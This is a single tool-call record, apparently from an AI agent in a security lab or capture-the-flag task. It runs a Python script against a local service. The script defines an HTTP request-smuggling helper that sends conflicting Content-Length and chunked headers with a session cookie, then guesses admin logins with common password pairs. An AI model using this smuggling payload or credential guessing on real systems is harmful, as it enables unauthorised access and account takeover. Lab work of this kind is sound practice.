# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, time\n\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\n\ndef smug(inner, follow):\n    body=('0\\r\\n\\r\\n'+inner).encode()\n    data=(f'POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n    s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n    s.sendall(data); time.sleep(0.6)\n    s.sendall(follow.encode())\n    s.settimeout(4); buf=b''\n    try:\n        while True:\n            c=s.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    s.close()\n    return buf\n\n# probe admin creds directly (normal request)\nimport urllib.request\nfor u,p in [('admin','admin'),('admin','password'),('admin','admin123'),('root','root'),('admin','123456')]:\n    import subprocess\n    r=subprocess.run(['curl','-s','-o','/dev/null','-w','%{http_code}','-X','POST','http://127.0.0.1:32862/login','-d',f'username={u}\u0026password={p}'],capture_output=True,text=True)\n    print(u,p,r.stdout)\nEOF"},"identifier":"probe_admin_creds"}
```

